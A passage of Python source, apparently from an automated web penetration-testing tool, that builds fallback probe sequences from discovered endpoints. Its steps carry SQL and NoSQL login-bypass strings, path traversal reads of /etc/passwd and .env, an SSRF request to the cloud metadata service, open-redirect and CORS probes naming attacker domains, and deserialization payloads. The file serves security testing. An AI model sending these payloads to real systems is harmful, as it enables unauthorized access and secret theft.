    for finding in findings:
        detail = finding.get("detail") if isinstance(finding.get("detail"), dict) else {}
        if detail.get("reference_kind") != "form":
            continue
        enctype = str(detail.get("enctype", "")).lower()
        file_fields = detail.get("file_input_names") or []
        if "multipart/form-data" in enctype and file_fields:
            return _clean_path(finding.get("value")), str(file_fields[0])
    return None, None


def _infer_ssrf_path(findings: list[dict]) -> str:
    """Find an endpoint that fetches URLs or webhooks, or return a standard test path."""
    for f in findings:
        v = _clean_path(f.get("value", ""))
        if any(kw in v.lower() for kw in ("/fetch", "/proxy", "/webhook", "/import", "/url", "/load", "/preview")):
            return v
    return "/api/fetch?url="


def _infer_redirect_path(findings: list[dict]) -> str:
    """Find an endpoint handling redirects or logins with return parameters."""
    for f in findings:
        v = _clean_path(f.get("value", ""))
        if any(kw in v.lower() for kw in ("/redirect", "/callback", "/out", "/login", "/oauth")):
            return v
    return "/login?next="


def _infer_profile_update_path(findings: list[dict]) -> str | None:
    """Find an endpoint for user profile or settings modification."""
    for f in findings:
        v = _clean_path(f.get("value", ""))
        if any(kw in v.lower() for kw in ("/user", "/profile", "/account", "/settings")):
            return v
    return None


def _infer_template_path(findings: list[dict]) -> str:
    """Find an endpoint likely to render user-controlled input via a template engine."""
    for f in findings:
        v = _clean_path(f.get("value", ""))
        if any(kw in v.lower() for kw in
               ("/render", "/template", "/report", "/preview", "/name",
                "/greeting", "/search", "/query", "/page", "/view")):
            return v
    # Fallback: any GET endpoint with a 'name', 'q', 'msg', or 'template' param
    for f in findings:
        d = str(f.get("detail", ""))
        if any(kw in d.lower() for kw in ("name=", "q=", "msg=", "template=", "text=")):
            return _clean_path(f.get("value", "/search"))
    return "/search"


def _infer_python_eval_surface(findings: list[dict]) -> dict | None:
    """Find an observed POST form that accepts a code-like expression field."""
    code_names = {"code", "formula", "expression", "expr", "calculation", "query"}
    for finding in findings:
        detail = finding.get("detail") if isinstance(finding.get("detail"), dict) else {}
        if detail.get("reference_kind") != "form":
            continue
        if str(detail.get("method") or "").upper() != "POST":
            continue
        fields = [str(name).casefold() for name in detail.get("input_names", [])]
        field = next((name for name in fields if name in code_names), None)
        if field:
            return {"path": _clean_path(finding.get("value")), "field": field, "form": True}
    # A route/body marker may be available even when the HTML form parser did
    # not expose its field names. Keep the fallback route-bound to the finding.
    for finding in findings:
        detail = finding.get("detail") if isinstance(finding.get("detail"), dict) else {}
        markers = {str(marker).casefold() for marker in detail.get("surface_markers", [])}
        path = _clean_path(finding.get("value"))
        if path and str(detail.get("method") or "").upper() == "POST" and markers & {"execute", "eval", "formula", "code"}:
            return {"path": path, "field": "code", "form": True}
    return None


def _infer_serialized_param_path(findings: list[dict]) -> str:
    """Find an endpoint that likely accepts a serialized cookie or body payload."""
    for f in findings:
        v = _clean_path(f.get("value", ""))
        if any(kw in v.lower() for kw in
               ("/api", "/rest", "/object", "/data", "/upload",
                "/import", "/deserialize", "/session")):
            return v
    return "/api/data"


def _infer_state_mutation_path(findings: list[dict]) -> str:
    """Find an endpoint that performs a stateful mutation — suitable for race condition testing."""
    for f in findings:
        v = _clean_path(f.get("value", ""))
        if any(kw in v.lower() for kw in
               ("/coupon", "/redeem", "/apply", "/transfer", "/pay",
                "/vote", "/confirm", "/activate", "/claim", "/use")):
            return v
    # Fallback: any POST-accepting endpoint
    for f in findings:
        if f.get("type") in ("endpoint", "hidden_endpoint"):
            d = str(f.get("detail", ""))
            if "post" in d.lower() or "200" in d:
                return _clean_path(f.get("value", "/api/action"))
    return "/api/action"


def _infer_graphql_path(findings: list[dict]) -> str:
    """Find the GraphQL endpoint from discovered findings."""
    for f in findings:
        v = _clean_path(f.get("value", ""))
        if any(kw in v.lower() for kw in ("/graphql", "/gql", "/graph", "/api/graphql")):
            return v
    return "/graphql"


def _infer_json_merge_path(findings: list[dict]) -> str:
    """Find an endpoint that merges user-supplied JSON — vulnerable to prototype pollution."""
    for f in findings:
        v = _clean_path(f.get("value", ""))
        if any(kw in v.lower() for kw in
               ("/settings", "/config", "/prefs", "/update", "/merge",
                "/user", "/profile", "/account")):
            return v
    return "/api/settings"


def _build_multi_session_idor_hypothesis(findings: list[dict], profile_spec: dict,
                                         workflow: dict) -> Hypothesis | None:
    """Build a profile-bound, two-regular-user BOLA read check."""
    if not isinstance(workflow, dict):
        return None
    try:
        register_path = _clean_path(workflow["register_path"])
        login_path = _clean_path(workflow["login_path"])
        create_mode = workflow["create_mode"]
        create_path = (_clean_path(workflow["create_path"])
                       if isinstance(workflow.get("create_path"), str) else None)
        object_path = _clean_path(workflow["object_path"])
        identity_field = workflow["identity_field"]
        password_field = workflow["password_field"]
        identity_template = workflow["identity_template"]
        auth_header = workflow["auth_header"]
        auth_prefix = workflow["auth_prefix"]
        token_path = workflow["token_path"]
        registration_id_path = workflow["registration_id_path"]
        principal_id_source = workflow["principal_id_source"]
        actor_id_path = workflow["principal_id_path"]
        actor_role_path = workflow["principal_role_path"]
        object_id_path = workflow["object_id_path"]
        owner_id_path = workflow["owner_id_path"]
        marker_path = workflow["marker_path"]
        marker_field = workflow["marker_field"]
    except (KeyError, TypeError):
        return None
    if (create_mode not in {"request", "owner_login"}
            or not all(isinstance(value, str) and value for value in (
            register_path, login_path, object_path, token_path,
            identity_field, password_field, identity_template, auth_header, registration_id_path,
            actor_id_path, object_id_path, owner_id_path,
            )) or not isinstance(auth_prefix, str)):
        return None
    if principal_id_source not in ("registration", "login") or (
            actor_role_path is not None and not isinstance(actor_role_path, str)):
        return None
    if create_mode == "request" and not all(isinstance(value, str) and value
                                             for value in (create_path, marker_path, marker_field)):
        return None

    uid = _unique_id()
    repeat_field = profile_spec.get("registration_repeat_field")
    credentials = {
        "owner_identity": identity_template.format(principal="owner", run=uid),
        "owner_password": f"Check-{uid}-Owner!",
        "actor_identity": identity_template.format(principal="actor", run=uid),
        "actor_password": f"Check-{uid}-Actor!",
    }
    if create_mode == "request":
        credentials["owner_marker"] = f"owner-marker-{uid}"
    headers = {"Content-Type": "application/json"}

    def registration_body(identity: str) -> dict:
        body = {identity_field: "{{" + identity + "_identity}}",
                password_field: "{{" + identity + "_password}}"}
        if isinstance(repeat_field, str) and repeat_field:
            body[repeat_field] = "{{" + identity + "_password}}"
        return body

    def session_header(variable: str) -> dict:
        return {auth_header: auth_prefix + "{{" + variable + "}}"}

    bound_object_path = re.sub(r"\{[^{}]+\}", "{{object_id}}", object_path)
    steps = [
        {"step_id": "OWNER-REGISTER", "principal_label": "owner",
         "method": "POST", "path": register_path,
         "headers": headers, "body": registration_body("owner"),
         "expect": {"status_in": [200, 201]},
         "extract": {"owner_id": registration_id_path},
         "note": "Create the first fresh regular test account"},
        {"step_id": "OWNER-LOGIN", "principal_label": "owner",
         "method": "POST", "path": login_path,
         "headers": headers,
         "body": {identity_field: "{{owner_identity}}", password_field: "{{owner_password}}"},
         "expect": {"status": 200},
         "extract": {"owner_token": token_path,
                     **({"object_id": object_id_path}
                        if create_mode == "owner_login" else {})},
         "note": ("Sign in as the object owner and capture its object ID"
                  if create_mode == "owner_login"
                  else "Sign in as the object owner and capture its identity")},
    ]
    if create_mode == "request":
        steps.append({
            "step_id": "OWNER-CREATE", "principal_label": "owner",
            "method": "POST", "path": create_path,
            "headers": {**session_header("owner_token"), **headers},
            "body": {marker_field: "{{owner_marker}}"},
            "expect": {"status_in": [200, 201], "json_equals": {
                owner_id_path: "{{owner_id}}", marker_path: "{{owner_marker}}",
            }},
            "extract": {"object_id": object_id_path},
            "note": "Create a uniquely marked object as the owner",
        })
    owner_read_expect = {"status": 200,
                         "json_equals": {owner_id_path: "{{owner_id}}"}}
    if create_mode == "request":
        owner_read_expect["json_equals"][marker_path] = "{{owner_marker}}"
    steps.extend([
        {"step_id": "OWNER-READ", "principal_label": "owner",
         "method": "GET", "path": bound_object_path,
         "headers": session_header("owner_token"), "body": None,
         "expect": owner_read_expect,
         "note": "Check that the owner can read the object"},
        {"step_id": "ACTOR-REGISTER", "principal_label": "actor",
         "method": "POST", "path": register_path,
         "headers": headers, "body": registration_body("actor"),
         "expect": {"status_in": [200, 201]},
         "extract": ({
             "principal_id": actor_id_path,
             **({"principal_role": actor_role_path} if actor_role_path else {}),
         } if principal_id_source == "registration" else {}),
         "note": "Create a second, distinct regular test account"},
        {"step_id": "ACTOR-LOGIN", "principal_label": "actor",
         "method": "POST", "path": login_path,
         "headers": headers,
         "body": {identity_field: "{{actor_identity}}", password_field: "{{actor_password}}"},
         "expect": {"status": 200},
         "extract": {
             "actor_token": token_path,
             **({"principal_id": actor_id_path}
                if principal_id_source == "login" else {}),
             **({"principal_role": actor_role_path}
                if actor_role_path and principal_id_source == "login" else {}),
         },
         "note": "Sign in as the second user and record its regular-user identity"},
        {"step_id": "ACTOR-READ", "principal_label": "actor",
         "method": "GET", "path": bound_object_path,
         "headers": session_header("actor_token"), "body": None,
         "expect": {"status": 200},
         "confirm": {
             "json_equals": {owner_id_path: "{{owner_id}}"},
             "json_not_equals": {owner_id_path: "{{principal_id}}"},
         },
         "note": "Check whether the second user can read the owner's object"},
    ])
    if create_mode == "request":
        steps[-1]["confirm"]["json_equals"][marker_path] = "{{owner_marker}}"
    return Hypothesis(
        chain_type="multi_session_idor_read", findings_used=findings,
        reasoning=("Profile-bound two-account check. The owner creates and reads a unique object, "
                   "then a separate regular account requests that object and is checked against "
                   "the recorded owner identity."),
        confidence=0.75, source="fallback", steps=steps,
        runtime_secrets=credentials,
    )


def _get_fallback_hypotheses(findings: list[dict], profile: str = "generic") -> dict[str, Hypothesis]:
    """Returns generic fallback hypotheses derived from ACTUAL discovered endpoints.
    These serve as a safety net when LLM-generated steps fail validation.
    Paths are inferred from the findings, not hardcoded for any specific app.
    """
    profile_spec = get_profile(profile)
    observed_login_path = _infer_login_path(findings, profile)
    login_path = observed_login_path or "/login"
    login_submission = _infer_login_submission(findings, profile=profile)
    register_path = _infer_register_path(findings, profile) or "/register"
    observed_protected_path = _infer_protected_path(
        findings, skip={login_path, register_path}, profile=profile
    )
    protected_path = observed_protected_path or "/admin"
    file_path = _infer_file_param_path(findings)
    ssrf_path = _infer_ssrf_path(findings)
    redirect_path = _infer_redirect_path(findings)
    profile_path = _infer_profile_update_path(findings)
    template_path = _infer_template_path(findings)
    python_eval_surface = _infer_python_eval_surface(findings)
    serial_path = _infer_serialized_param_path(findings)
    state_path = _infer_state_mutation_path(findings)
    graphql_path = _infer_graphql_path(findings)
    json_merge_path = _infer_json_merge_path(findings)
    upload_path, upload_field = _infer_upload_form(findings)
    idor_workflow = profile_spec.get("idor_workflow")
    multi_session_idor = (_build_multi_session_idor_hypothesis(
        findings, profile_spec, idor_workflow,
    ) if isinstance(idor_workflow, dict) else None)

    profile_name = (profile or "generic").lower()
    # PHP form applications commonly expose .php endpoints and establish a
    # cookie session rather than returning a JSON bearer token. Keep the
    # fallback library usable for JSON APIs while adapting the request shape
    # to the evidence already present in reconnaissance.
    form_app = any(
        str(f.get("value", "")).lower().endswith(".php")
        or "<form" in str(f.get("detail", "")).lower()
        or "application/x-www-form-urlencoded" in str(f.get("detail", "")).lower()
        for f in findings
    )
    post_headers = {"Content-Type": "application/x-www-form-urlencoded"} if form_app else {"Content-Type": "application/json"}
    post_format = "form" if form_app else None
    cookie_session = form_app
    uid = _unique_id()
    reg_domain = profile_spec["registration_domain"]
    reg_email = f"test_{uid}@{reg_domain}"
    reg_username = f"testuser_{uid}"
    reg_pass = "Aa1!" + secrets.token_urlsafe(24)
    registration_fields = set(profile_spec.get("registration_fields", ()))
    observed_privilege_fields = set()
    registration_evidence = next((finding for finding in findings
                                  if isinstance(finding, dict)
                                  and _route_path(_clean_path(finding.get("value")))
                                  == _route_path(register_path)
                                  and isinstance(finding.get("detail"), dict)
                                  and str(finding["detail"].get("method") or "").upper()
                                  == str(profile_spec.get("register_method") or "POST").upper()), None)
    if isinstance(registration_evidence, dict):
        detail = registration_evidence.get("detail") if isinstance(
            registration_evidence.get("detail"), dict) else {}
        for key in ("input_names", "body_fields", "parameter_names"):
            values = detail.get(key) or []
            if isinstance(values, str):
                values = [values]
            if isinstance(values, (list, tuple, set)):
                registration_fields.update(str(value) for value in values if isinstance(value, str))
        semantics = detail.get("field_semantics")
        if isinstance(semantics, dict):
            observed_privilege_fields.update(
                field for field, meaning in semantics.items()
                if isinstance(field, str)
                and str(meaning).casefold() in {"privilege", "authorization_level"}
            )
    # Keep generated test credentials out of the deterministic plan. The
    # validator substitutes these runtime-only values immediately before use.
    identity_field = str(profile_spec.get("registration_identity_field") or "email")
    password_field = str(profile_spec.get("registration_password_field") or "password")
    login_identity_field = str(profile_spec.get("login_identity_field") or identity_field)
    login_password_field = str(profile_spec.get("login_password_field") or password_field)
    identity_value = "{{reg_email}}" if identity_field.casefold() in {"email", "e-mail"} else "{{reg_username}}"
    registration_body = {identity_field: identity_value, password_field: "{{reg_pass}}"}
    registration_body.update(profile_spec.get("registration_field_values", {}))
    repeat_field = profile_spec.get("registration_repeat_field")
    if repeat_field in registration_fields:
        registration_body[repeat_field] = "{{reg_pass}}"
    for field in set(profile_spec.get("privilege_fields", ())) | observed_privilege_fields:
        if field in registration_fields:
            if field in profile_spec.get("privilege_values", {}):
                registration_body[field] = profile_spec["privilege_values"][field]
    token_path = profile_spec.get("token_paths", ("token",))[0]
    def request_format(path, content_type_key):
        configured = str(profile_spec.get(content_type_key) or "").casefold()
        if "json" in configured:
            return "json"
        if "x-www-form-urlencoded" in configured:
            return "form"
        return _request_format_for_path(path, findings)

    register_format = request_format(register_path, "register_content_type")
    login_format = request_format(login_path, "login_content_type")
    register_headers = {
        "Content-Type": "application/x-www-form-urlencoded"
        if register_format == "form" else "application/json"
    }
    login_headers = {
        "Content-Type": "application/x-www-form-urlencoded"
        if login_format == "form" else "application/json"
    }
    login_fields = tuple(profile_spec.get("login_fields", ()))
    if not login_fields:
        login_fields = (login_identity_field, login_password_field)
    login_body = dict(profile_spec.get("login_field_values", {}))
    for field in login_fields:
        if field == login_identity_field:
            login_body[field] = identity_value
        elif field == login_password_field:
            login_body[field] = "{{reg_pass}}"
    registration_expect = {"status_in": [200, 201]}
    if isinstance(profile_spec.get("registration_assertion"), dict):
        registration_expect["json_equals"] = dict(profile_spec["registration_assertion"])
    registration_extract = {}

    login_expect = {"status_in": [200, 201]}
    if token_path and login_format != "form":
        login_expect["json_has"] = token_path

    admin_confirmation = profile_spec.get("admin_confirmation")
    has_admin_confirmation = (
        isinstance(admin_confirmation, dict)
        and (bool(admin_confirmation.get("json_equals"))
             or (admin_confirmation.get("body_differs_from_unauthenticated") is True
                 and str(profile_spec.get("protected_method") or "GET").upper() in {"GET", "HEAD"}))
    )
    protected_expect = {"status_in": [200, 201]}
    if (isinstance(admin_confirmation, dict)
            and admin_confirmation.get("body_differs_from_unauthenticated") is True
            and str(profile_spec.get("protected_method") or "GET").upper() in {"GET", "HEAD"}):
        protected_expect = {"status": 200, "body_differs_from_unauthenticated": True}

    mass_assignment_steps = [{
        "method": str(profile_spec.get("register_method") or "POST").upper(),
        "path": register_path,
        "headers": register_headers,
        "body": dict(registration_body),
        **({"extract": registration_extract} if registration_extract else {}),
        **({"body_format": "form"} if register_format == "form" else {}),
        "expect": dict(registration_expect),
        "note": f"Register at {register_path} and check the exact returned privilege field",
    }]
    if observed_login_path and observed_protected_path:
        auth_header = str(profile_spec.get("auth_header") or "Authorization")
        auth_prefix = str(profile_spec.get("auth_prefix") or "")
        protected_method = str(profile_spec.get("protected_method") or "GET").upper()
        mass_assignment_steps.extend([
            {
                "method": str(profile_spec.get("login_method") or "POST").upper(),
                "path": observed_login_path,
                "headers": login_headers,
                "body": dict(login_body),
                **({"body_format": "form"} if login_format == "form" else
                   ({"extract": {"token": token_path}} if token_path else {})),
                "expect": dict(login_expect),
                "note": "Log in with the newly registered account and require the profile's token field",
            },
            {
                "method": protected_method,
                "path": observed_protected_path,
                "headers": {} if login_format == "form" else {
                    auth_header: f"{auth_prefix}{{{{token}}}}"
                },
                "body": None,
                "expect": dict(protected_expect),
                **({"confirm": dict(admin_confirmation)} if has_admin_confirmation else {}),
                "note": f"Check authenticated access to {observed_protected_path} against its unauthenticated response",
            },
        ])

    hypotheses = {
        "nosql_injection_login": Hypothesis(
            chain_type="nosql_injection_login",
            findings_used=findings,
            reasoning=(
                f"Fallback: send one bounded NoSQL $ne login probe to the observed "
                f"Express/Node submission route {login_submission['path'] if login_submission else login_path}. "
                "A response match is an observation; confirmation still needs an authenticated "
                "effect or a signed lab-oracle match."
            ),
            confidence=0.55,
            source="fallback",
            steps=[{
                "method": "POST",
                "path": login_submission["path"] if login_submission else login_path,
                "headers": ({"Content-Type": "application/x-www-form-urlencoded"}
                            if login_submission and login_submission["form"]
                            else {"Content-Type": "application/json"}),
                "body": (
                    {
                        f"{login_submission['username_field']}[$ne]": "__web_chain_nonexistent__",
                        f"{login_submission['password_field']}[$ne]": "__web_chain_nonexistent__",
                    }
                    if login_submission and login_submission["form"] else {
                        (login_submission["username_field"] if login_submission else "email"): {"$ne": None},
                        (login_submission["password_field"] if login_submission else "password"): {"$ne": None},
                    }
                ),
                **({"body_format": "form"} if login_submission and login_submission["form"] else {}),
                "allow_redirects": False,
                "expect": {
                    "status_in": [200, 201, 202, 204, 302, 303],
                    "body_does_not_contain": [
                        "invalid credentials", "incorrect password", "login failed",
                        "unauthorized", "access denied",
                    ],
                },
                "note": "Single bounded $ne operator probe; response alone is not proof of authentication",
            }],
        ),
        "credential_login": Hypothesis(
            chain_type="credential_login",
            findings_used=findings,
            reasoning=(
                f"Fallback: make one login attempt against the observed submission route "
                f"{login_submission['path'] if login_submission else login_path} using a "
                "redacted credential candidate discovered in the observed response. Values remain runtime-only."
            ),
            confidence=0.65,
            source="fallback",
            steps=[{
                "method": "POST",
                "path": login_submission["path"] if login_submission else login_path,
                "headers": ({"Content-Type": "application/x-www-form-urlencoded"}
                            if login_submission and login_submission["form"]
                            else {"Content-Type": "application/json"}),
                "body": {
                    (login_submission["username_field"] if login_submission else "email"): "{{credential_username}}",
                    (login_submission["password_field"] if login_submission else "password"): "{{credential_password}}",
                },
                **({"body_format": "form"} if login_submission and login_submission["form"] else {}),
                "allow_redirects": False,
                "extract_header": {"profile_url": "Location"},
                "expect": {
                    "status_in": [200, 201, 202, 204, 302, 303],
                    "body_does_not_contain": [
                        "invalid credentials", "incorrect password", "login failed",
                        "unauthorized", "access denied",
                    ],
                },
                "note": "One login attempt with the redacted exposed pair; no retries or credential guessing",
            }, {
                "method": "GET",
                "path": "{{profile_url}}",
                "headers": {},
                "body": None,
                "expect": {
                    "status": 200,
                    "body_differs_from_unauthenticated": True,
                    "body_does_not_contain": [
                        "please log in", "please sign in", "not logged in",
                        "invalid credentials", "unauthorized", "access denied",
                    ],
                },
                "note": "Compare the discovered profile URL without and with the login session; a public unchanged profile is not authentication evidence",
            }],
        ),
        "sqli_auth_bypass_to_idor": Hypothesis(
            chain_type="sqli_auth_bypass_to_idor",
            findings_used=findings,
            reasoning=(
                f"Fallback: attempt SQL injection at discovered auth endpoint {login_path} "
                f"to bypass authentication, then reuse the captured token to access "
                f"{protected_path} via IDOR/BOLA."
            ),
            confidence=0.5,
            source="fallback",
            steps=[
                {
                    "method": "POST",
                    "path": login_path,
                    "headers": post_headers,
                    "body": {"email": "' OR '1'='1", "password": "x", "username": "' OR '1'='1"},
                    **({"body_format": post_format} if post_format else {"extract": {"token": "token"}}),
                    "expect": {"status_in": [200, 201]},
                    "note": f"Attempt SQL injection at {login_path} to capture a session token",
                },
                {
                    "method": "GET",
                    "path": protected_path,
                    "headers": {} if cookie_session else {"Authorization": "Bearer {{token}}"},
                    "body": None,
                    "expect": {"status_in": [200, 201]},
                    "note": f"Reuse captured token to access {protected_path} via IDOR",
                },
            ],
        ),
        "jwt_forgery_to_admin": (
            _build_profile_jwt_hypothesis(findings, profile_spec)
            or Hypothesis(
                chain_type="jwt_forgery_to_admin",
                findings_used=findings,
                reasoning=(
                    "No JWT test was proposed because the selected application profile "
                    "does not provide a complete login, token, access-control, and effect contract."
                ),
                confidence=0.0,
                source="abstained",
                steps=[],
            )
        ),
        "mass_assignment_to_admin": Hypothesis(
            chain_type="mass_assignment_to_admin",
            findings_used=findings,
            reasoning=(
                f"Check whether the registration route {register_path}, supported by recon or "
                "the selected operator profile, returns the "
                "requested privilege field. A registration response can establish an E1 "
                "observation; login and protected-route steps are included only when both "
                "routes are scanner-discovered or explicitly declared by the selected profile."
            ),
            confidence=0.5,
            source="fallback",
            steps=mass_assignment_steps,
            runtime_secrets={"reg_email": reg_email, "reg_pass": reg_pass,
                             "reg_username": reg_username},
        ),
        "path_traversal_to_secret_leak": Hypothesis(
            chain_type="path_traversal_to_secret_leak",
            findings_used=findings,
            reasoning=(
                f"Fallback: request sensitive configuration/environment file using path traversal "
                f"via {file_path}, extract disclosed credentials or tokens, and test against {protected_path}."
            ),
            confidence=0.4,
            source="fallback",
            steps=[
                {
                    "method": "GET",
                    "path": f"{file_path}../../../../etc/passwd" if "?" in file_path else f"{file_path}/../../../../etc/passwd",
                    "headers": {},
                    "body": None,
                    "expect": {"status": 200, "body_regex": r"root:.*:0:0:"},
                    "note": "Verify arbitrary file reading via path traversal sequence",
                },
                {
                    "method": "GET",
                    "path": f"{file_path}../../../../.env" if "?" in file_path else f"{file_path}/../../../../.env",
                    "headers": {},
                    "body": None,
                    "expect": {"status_in": [200, 201], "body_does_not_contain": ["404 Not Found", "Cannot GET"]},
                    "note": "Retrieve application environment configuration and secret keys",
                },
            ],
        ),
        "ssrf_to_internal_metadata": Hypothesis(
            chain_type="ssrf_to_internal_metadata",
            findings_used=findings,
            reasoning=(
                f"Fallback: submit an internal metadata URL parameter to {ssrf_path} to query "
                f"cloud instance metadata or internal services."
            ),
            confidence=0.4,
            source="fallback",
            steps=[
                {
                    "method": "GET",
                    "path": f"{ssrf_path}http://169.254.169.254/latest/meta-data/" if "?" in ssrf_path else f"{ssrf_path}?url=http://169.254.169.254/latest/meta-data/",
                    "headers": {},
                    "body": None,
                    "expect": {"status": 200},
                    "note": "Verify SSRF reaching cloud instance metadata service",
                },
            ],
        ),
        "cors_misconfig_to_data_theft": Hypothesis(
            chain_type="cors_misconfig_to_data_theft",
            findings_used=findings,
            reasoning=(
                f"Fallback: send request with arbitrary Origin to {protected_path} "
                f"to evaluate if Access-Control-Allow-Origin reflects origin with credentials permitted."
            ),
            confidence=0.5,
            source="fallback",
            steps=[
                {
                    "method": "GET",
                    "path": protected_path,
                    "headers": {"Origin": "https://evil-cross-origin.example.com"},
                    "body": None,
                    "expect": {
                        "status_in": [200, 201, 204, 304],
                        "header_has": {"Access-Control-Allow-Origin": "evil-cross-origin.example.com"},
                    },
                    "note": "Test CORS origin reflection on authenticated endpoint",
                },
            ],
        ),
        "open_redirect_to_auth_theft": Hypothesis(
            chain_type="open_redirect_to_auth_theft",
            findings_used=findings,
            reasoning=(
                f"Fallback: supply an external redirect destination to {redirect_path} to test "
                f"whether authentication workflows allow redirecting tokens/callbacks offsite."
            ),
            confidence=0.4,
            source="fallback",
            steps=[
                {
                    "method": "GET",
                    "path": f"{redirect_path}https://attacker.example.com" if "?" in redirect_path else f"{redirect_path}?url=https://attacker.example.com",
                    "headers": {},
                    "body": None,
                    "allow_redirects": False,
                    "expect": {
                        "status_in": [301, 302, 303, 307, 308],
                        "header_has": {"Location": "attacker.example.com"},
                    },
                    "note": "Verify unvalidated redirect response status and Location header",
                },
            ],
        ),
        "idor_to_account_takeover": Hypothesis(
            chain_type="idor_to_account_takeover",
            findings_used=findings,
            reasoning=(
                f"Fallback: submit a modified email or role update to user endpoint {profile_path} "
                f"with a different user identifier to evaluate broken object-level authorization."
            ),
            confidence=0.4,
            source="fallback",
            steps=[
                {
                    "method": "PUT",
                    "path": profile_path,
                    "headers": {"Content-Type": "application/json"},
                    "body": {"email": reg_email, "role": "admin"},
                    "expect": {"status_in": [200, 201, 204]},
                    "note": "Verify profile update on target object ID",
                },
            ],
        ),
        "multi_session_idor_read": multi_session_idor or Hypothesis(
            chain_type="multi_session_idor_read", findings_used=findings,
            reasoning="No application profile defines an observed two-account object-read workflow.",
            confidence=0.0, source="fallback", steps=[],
        ),

        # ── CTF-focused chain archetypes ─────────────────────────────
        "ssti_to_rce": Hypothesis(
            chain_type="ssti_to_rce",
            findings_used=findings,
            reasoning=(
                f"Fallback: probe {template_path} with arithmetic template expressions "
                f"({{{{7*7}}}}, ${{7*7}}, #{{7*7}}) to detect server-side template evaluation, "
                f"then escalate to file read (e.g. /etc/passwd) via engine-specific payloads."
            ),
            confidence=0.5,
            source="fallback",
            steps=[
                {
                    "method": "GET",
                    "path": template_path,
                    "params": {"name": "{{7*7}}"},
                    "headers": {},
                    "body": None,
                    "expect": {"body_contains": "49"},
                    "note": "Jinja2/Twig SSTI probe: arithmetic expression {{7*7}} should render as 49",
                },
                {
                    "method": "GET",
                    "path": template_path,
                    "params": {"name": "${7*7}"},
                    "headers": {},
                    "body": None,
                    "expect": {"body_contains": "49"},
                    "note": "FreeMarker/Mako SSTI probe: ${7*7} rendered as 49 confirms evaluation",
                },
            ],
        ),
        "python_eval_to_rce": Hypothesis(
            chain_type="python_eval_to_rce",
            findings_used=findings,
            reasoning=(
                f"Fallback: submit bounded arithmetic expressions to the observed code/formula "
                f"surface {python_eval_surface['path'] if python_eval_surface else 'unresolved'} "
                "and treat a distinctive numeric result as evaluation evidence only. "
                "OS-command reachability is intentionally out of scope and requires human review."
            ),
            confidence=0.55,
            source="fallback",
            steps=(
                [{
                    "method": "POST",
                    "path": python_eval_surface["path"] if python_eval_surface else "/execute",
                    "headers": {"Content-Type": "application/x-www-form-urlencoded"},
                    "body_format": "form",
                    "body": {python_eval_surface["field"] if python_eval_surface else "code": "2**64"},
                    "expect": {"status": 200, "body_contains": "18446744073709551616"},
                    "note": "Bounded arithmetic probe with a unique 20-digit result; numeric output indicates evaluation, not OS command execution",
                }, {
                    "method": "POST",
                    "path": python_eval_surface["path"] if python_eval_surface else "/execute",
                    "headers": {"Content-Type": "application/x-www-form-urlencoded"},
                    "body_format": "form",
                    "body": {python_eval_surface["field"] if python_eval_surface else "code": "999999*999999"},
                    "expect": {"status": 200, "body_contains": "999998000001"},
                    "note": "Second bounded arithmetic probe with a unique 12-digit result for repeatability",
                }]
            ),
        ),
        "php_type_juggling_to_auth_bypass": Hypothesis(
            chain_type="php_type_juggling_to_auth_bypass",
            findings_used=findings,
            reasoning=(
                f"Fallback: probe {login_path} with PHP loose-comparison payloads — "
                f"JSON true, integer 0, and magic-hash password values — to detect "
                f"type juggling authentication bypass."
            ),
            confidence=0.5,
            source="fallback",
            steps=[
                {
                    "method": "POST",
                    "path": login_path,
                    "headers": post_headers if form_app else {"Content-Type": "application/json"},
                    "body": {"username": "admin", "password": True},
                    **({"body_format": post_format} if post_format else {}),
                    "expect": {"status_in": [200, 302], "header_does_not_contain": {"Location": ["error=1", "error=true"]}},
                    "note": "PHP type juggling: JSON boolean true == any non-empty string in loose comparison",
                },
                {
                    "method": "POST",
                    "path": login_path,
                    "headers": post_headers if form_app else {"Content-Type": "application/json"},
                    "body": {"username": "admin", "password": 0},
                    **({"body_format": post_format} if post_format else {}),
                    "expect": {"status_in": [200, 302], "header_does_not_contain": {"Location": ["error=1", "error=true"]}},
                    "note": "PHP type juggling: integer 0 == '0abc...' in loose comparison (== not ===)",
                },
                {
                    "method": "POST",
                    "path": login_path,
                    "headers": post_headers if form_app else {"Content-Type": "application/json"},
                    "body": {"username": "admin", "password": "240610708"},
                    **({"body_format": post_format} if post_format else {}),
                    "expect": {"status_in": [200, 302], "header_does_not_contain": {"Location": ["error=1", "error=true"]}, "body_does_not_contain": ["invalid", "denied", "wrong"]},
                    "note": "Magic MD5 hash collision: '240610708' MD5 starts with 0e (== 0 in PHP)",
                },
            ],
        ),
        "insecure_deserialization_to_rce": Hypothesis(
            chain_type="insecure_deserialization_to_rce",
            findings_used=findings,
            reasoning=(
                f"Fallback: probe {serial_path} and common cookie headers with serialized "
                f"object markers to detect PHP/Python/Java deserialization endpoints, "
                f"then verify arbitrary code execution via a timing or file-read probe."
            ),
            confidence=0.4,
            source="fallback",
            steps=[
                {
                    "method": "POST",
                    "path": serial_path,
                    "headers": {"Content-Type": "application/x-www-form-urlencoded"},
                    "body": {"data": "O:8:\"stdClass\":0:{}"},
                    "expect": {"status_in": [200, 201, 500]},
                    "note": "PHP serialized object probe: O:8:\"stdClass\":0:{} — 500 may indicate deserialization attempted",
                },
                {
                    "method": "GET",
                    "path": serial_path,
                    "headers": {"Cookie": "data=gASVDgAAAAAAAACMA2RpcpSMA2NwdZSFlC4="},
                    "body": None,
                    "expect": {"status_in": [200, 400, 500]},
                    "note": "Python pickle probe via cookie — abnormal 500 response may indicate deserialization",
                },
            ],
        ),
        "race_condition_to_privilege": Hypothesis(
            chain_type="race_condition_to_privilege",
            findings_used=findings,
            reasoning=(
                f"Fallback: collect a sequential response from the candidate state-mutation "
                f"endpoint {state_path}. This does not test concurrent behavior or establish "
                f"a race condition."
            ),
            confidence=0.4,
            source="fallback",
            steps=[
                {
                    "method": "POST",
                    "path": state_path,
                    "headers": {"Content-Type": "application/json"},
                    "body": {"code": "TESTRACE", "amount": 1},
                    "expect": {"status_in": [200, 201, 204, 400]},
                    "note": (
                        "Sequential response observation only; status codes do not establish "
                        "state change or a race condition."
                    ),
                },
            ],
        ),
        "file_upload_to_rce": Hypothesis(
            chain_type="file_upload_to_rce",
            findings_used=findings,
            reasoning=(
                f"Fallback: submit a benign canary file to the discovered multipart upload "
                f"form {upload_path or '/upload'} using field {upload_field or 'file'} and "
                "try a bounded image and extension variant matrix. A chain is confirmed "
                "only when the PHP canary marker is returned."
            ),
            confidence=0.2,
